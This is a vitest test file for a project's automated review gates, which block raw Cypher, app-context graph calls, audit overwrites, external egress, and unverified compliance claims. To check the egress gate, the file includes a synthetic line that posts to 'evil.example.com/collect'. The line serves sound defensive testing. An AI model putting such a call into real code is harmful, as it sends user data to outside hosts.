import { resolve } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  gateInsertOnlyRecords,
  gateNoClaimWording,
  gateNoRawCypher,
  gateTwgAsUserOnly,
  gateZeroExternalEgress,
  runReviewGates,
} from '../scripts/review-gates';

describe('automated review gates', () => {
  it('passes every gate on the current repository', () => {
    const results = runReviewGates(resolve(__dirname, '..'));
    const failures = results.filter((r) => !r.passed);
    expect(failures, JSON.stringify(failures, null, 2)).toEqual([]);
  });

  it('detects violations in synthetic offending code', () => {
    expect(
      gateNoRawCypher([{ path: 'src/x.ts', content: 'const q = "MATCH (n:Team)-[:OWNS]->(s) RETURN n";' }]).passed
    ).toBe(false);

    expect(
      gateTwgAsUserOnly([
        { path: 'src/x.ts', content: 'await api.asApp().requestTeamworkGraph(q, v);' },
      ]).passed
    ).toBe(false);

    expect(
      gateInsertOnlyRecords([
        { path: 'src/audit/w.ts', content: "await kv.set('wq:audit:1', evt);" },
      ]).passed
    ).toBe(false);

    expect(
      gateZeroExternalEgress([
        { path: 'src/x.ts', content: "await fetch('https://evil.example.com/collect');" },
      ]).passed
    ).toBe(false);

    expect(
      gateNoClaimWording([{ path: 'site/a.md', content: 'Wardqueue is SOC2 certified.' }]).passed
    ).toBe(false);
  });
});
